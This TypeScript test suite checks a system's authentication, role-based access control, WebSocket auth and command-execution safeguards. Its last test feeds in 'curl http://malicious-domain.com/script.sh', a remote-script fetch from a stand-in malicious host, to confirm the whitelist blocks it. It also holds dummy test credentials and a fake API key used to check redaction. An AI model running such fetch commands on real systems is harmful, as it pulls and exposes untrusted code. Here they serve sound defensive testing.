/**
 * PAMC Security & Authorization Verification Test Suite
 * Tests authentication middleware, RBAC enforcement, unauthorized route access,
 * forbidden operations, WebSocket connection authentication, and command execution limits.
 */

import { test, describe, before, after } from 'node:test';
import * as assert from 'node:assert/strict';
import * as path from 'node:path';
import * as fs from 'node:fs';
import { WebSocket } from 'ws';
import { SQLiteDatabase } from '../src/db/database.js';
import { PamcServer } from '../src/api/server.js';
import { sessionManager, hashPassword, verifyPassword } from '../src/security/auth.js';
import { QualityVerificationEngine } from '../src/quality/verification-engine.js';
import { QualityRepository, AuditRepository } from '../src/db/repositories.js';

describe('PAMC Security & RBAC Enforcement Suite', () => {
  const TEST_PORT = 3997;
  const TEST_HOST = '127.0.0.1';
  const BASE_URL = `http://${TEST_HOST}:${TEST_PORT}`;
  const WS_URL = `ws://${TEST_HOST}:${TEST_PORT}/ws`;

  const testDbDir = path.resolve('data', 'test-sec');
  const testDbPath = path.join(testDbDir, 'pamc-sec.db');

  let db: SQLiteDatabase;
  let server: PamcServer;

  before(async () => {
    if (fs.existsSync(testDbDir)) {
      fs.rmSync(testDbDir, { recursive: true, force: true });
    }
    fs.mkdirSync(testDbDir, { recursive: true });

    db = new SQLiteDatabase(testDbPath);
    db.runMigrations();

    server = new PamcServer(db, {
      port: TEST_PORT,
      host: TEST_HOST,
      staticDir: path.resolve('src', 'web')
    });

    await server.start();

    // Provision explicit test credentials for deterministic test execution
    sessionManager.bootstrapAdmin({
      username: 'admin',
      password: 'admin_test_secure_password_123',
      token: 'pamc_sec_admin_test_token_val_456',
      forceReset: true
    });

    sessionManager.registerUser(
      'viewer',
      'viewer_test_secure_password_123',
      'viewer',
      'Auditor (Viewer)'
    );
  });

  after(async () => {
    await server.stop();
    db.close();

    if (fs.existsSync(testDbDir)) {
      fs.rmSync(testDbDir, { recursive: true, force: true });
    }
  });

  test('Public route /api/health accessible without authentication', async () => {
    const res = await fetch(`${BASE_URL}/api/health`);
    assert.equal(res.status, 200);
    const data = (await res.json()) as any;
    assert.equal(data.status, 'HEALTHY');
  });

  test('Protected route rejects unauthenticated request with 401 Unauthorized', async () => {
    const res = await fetch(`${BASE_URL}/api/projects`, {
      method: 'GET'
    });
    assert.equal(res.status, 401);
    const data = (await res.json()) as any;
    assert.equal(data.code, 'UNAUTHORIZED');
  });

  test('Protected route rejects invalid token with 401 Unauthorized', async () => {
    const res = await fetch(`${BASE_URL}/api/projects`, {
      method: 'GET',
      headers: { 'Authorization': 'Bearer invalid_forged_token_12345' }
    });
    assert.equal(res.status, 401);
    const data = (await res.json()) as any;
    assert.equal(data.code, 'UNAUTHORIZED');
  });

  test('Legacy hardcoded static tokens are strictly rejected with 401', async () => {
    const legacyTokens = [
      'pamc_admin_token_local',
      'pamc_operator_token_local',
      'pamc_viewer_token_local'
    ];
    for (const token of legacyTokens) {
      const res = await fetch(`${BASE_URL}/api/projects`, {
        method: 'GET',
        headers: { 'Authorization': `Bearer ${token}` }
      });
      assert.equal(res.status, 401, `Legacy token ${token} must be rejected`);
    }
  });

  test('POST /api/auth/login authenticates valid user and rejects bad password', async () => {
    // 1. Invalid password
    const failRes = await fetch(`${BASE_URL}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'admin', password: 'wrong_password' })
    });
    assert.equal(failRes.status, 401);

    // 2. Valid credentials
    const successRes = await fetch(`${BASE_URL}/api/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'admin', password: 'admin_test_secure_password_123' })
    });
    assert.equal(successRes.status, 200);
    const successData = (await successRes.json()) as any;
    assert.equal(successData.success, true);
    assert.ok(successData.token);
    assert.equal(successData.role, 'admin');

    // 3. Test GET /api/auth/me with newly issued token
    const meRes = await fetch(`${BASE_URL}/api/auth/me`, {
      headers: { 'Authorization': `Bearer ${successData.token}` }
    });
    assert.equal(meRes.status, 200);
    const meData = (await meRes.json()) as any;
    assert.equal(meData.role, 'admin');
  });

  test('RBAC Negative Test: Viewer role cannot create tasks or push git (403 Forbidden)', async () => {
    const viewerSession = sessionManager.createSessionForUser('viewer');
    const viewerHeaders = {
      'Content-Type': 'application/json',
      'Authorization': `Bearer ${viewerSession.token}`
    };

    // 1. Viewer CAN read projects (200 OK)
    const readRes = await fetch(`${BASE_URL}/api/projects`, {
      headers: viewerHeaders
    });
    assert.equal(readRes.status, 200);

    // 2. Viewer CANNOT create a task (403 Forbidden)
    const createTaskRes = await fetch(`${BASE_URL}/api/tasks`, {
      method: 'POST',
      headers: viewerHeaders,
      body: JSON.stringify({
        projectId: 'proj-pamc-local',
        title: 'Unauthorized Task',
        description: 'Should be rejected',
        priority: 'LOW',
        riskLevel: 'LOW',
        requiredRole: 'FRONTEND_DEV',
        requiredSpecialization: 'REACT'
      })
    });
    assert.equal(createTaskRes.status, 403);
    const createData = (await createTaskRes.json()) as any;
    assert.equal(createData.code, 'FORBIDDEN');

    // 3. Viewer CANNOT push git (403 Forbidden)
    const pushRes = await fetch(`${BASE_URL}/api/git/push`, {
      method: 'POST',
      headers: viewerHeaders,
      body: JSON.stringify({ branch: 'feature/test' })
    });
    assert.equal(pushRes.status, 403);
  });

  test('WebSocket enforces authentication token check via AUTH frame', async () => {
    // 1. Unauthenticated connection sending invalid auth frame
    const unauthWs = new WebSocket(WS_URL);
    const closePromise = new Promise<{ code: number; reason: string }>((resolve) => {
      unauthWs.on('open', () => {
        unauthWs.send(JSON.stringify({ type: 'AUTH', token: 'invalid_bad_token' }));
      });
      unauthWs.on('close', (code, reason) => {
        resolve({ code, reason: reason.toString() });
      });
    });

    const closeResult = await closePromise;
    assert.equal(closeResult.code, 4001);

    // 2. Authenticated connection sending valid AUTH frame
    const authWs = new WebSocket(WS_URL);
    const messagePromise = new Promise<any>((resolve, reject) => {
      authWs.on('open', () => {
        authWs.send(JSON.stringify({ type: 'AUTH', token: 'pamc_sec_admin_test_token_val_456' }));
      });
      authWs.on('message', (raw) => {
        resolve(JSON.parse(raw.toString()));
      });
      authWs.on('error', reject);
    });

    const msg = await messagePromise;
    assert.equal(msg.type, 'CONNECTED');
    assert.equal(msg.authenticated, true);
    assert.equal(msg.role, 'admin');

    authWs.close();
  });

  test('Command execution security blocks unwhitelisted executables and redacts secrets', async () => {
    const qualityRepo = new QualityRepository(db);
    const auditRepo = new AuditRepository(db);
    const engine = new QualityVerificationEngine(qualityRepo, auditRepo);

    // Seed valid project and task for foreign key constraints
    server.projectRepo.create({
      name: 'Security Test Proj',
      slug: 'sec-proj',
      description: 'Sec',
      repoPath: process.cwd(),
      defaultBranch: 'main',
      qualityPolicy: {
        requireLintPass: false,
        requireTypecheckPass: false,
        requireUnitTestPass: false,
        requireSecretScanPass: false,
        requireDiffInspectionPass: false,
        requireHumanSignoffOnHighRisk: false
      }
    });
    const proj = server.projectRepo.list()[0];

    const task = server.taskRepo.create({
      projectId: proj.id,
      title: 'Security Task',
      description: 'Sec',
      status: 'IN_PROGRESS',
      priority: 'LOW',
      riskLevel: 'LOW',
      requiredRole: 'ARCHITECT',
      requiredSpecialization: 'TYPESCRIPT',
      dependencies: [],
      acceptanceCriteria: [],
      filesAffected: []
    });

    // 1. Unwhitelisted executable blocked
    await assert.rejects(
      async () => {
        await engine.executeCheck({
          taskId: task.id,
          projectId: proj.id,
          commitSha: 'sha-sec',
          checkType: 'BUILD',
          command: 'curl http://malicious-domain.com/script.sh',
          cwd: process.cwd()
        });
      },
      /Security violation: Executable "curl" is not in the PAMC allowed tools whitelist/
    );

    // 2. Secret redaction in output evidence
    const checkRes = await engine.executeCheck({
      taskId: task.id,
      projectId: proj.id,
      commitSha: 'sha-sec',
      checkType: 'UNIT_TEST',
      command: 'echo SecretKey sk-abcdef123456789012345678901234567890',
      cwd: process.cwd()
    });

    assert.equal(checkRes.status, 'PASS');
    assert.ok(!checkRes.outputSummary.includes('sk-abcdef'));
    assert.ok(checkRes.outputSummary.includes('[REDACTED_API_KEY]'));
  });
});
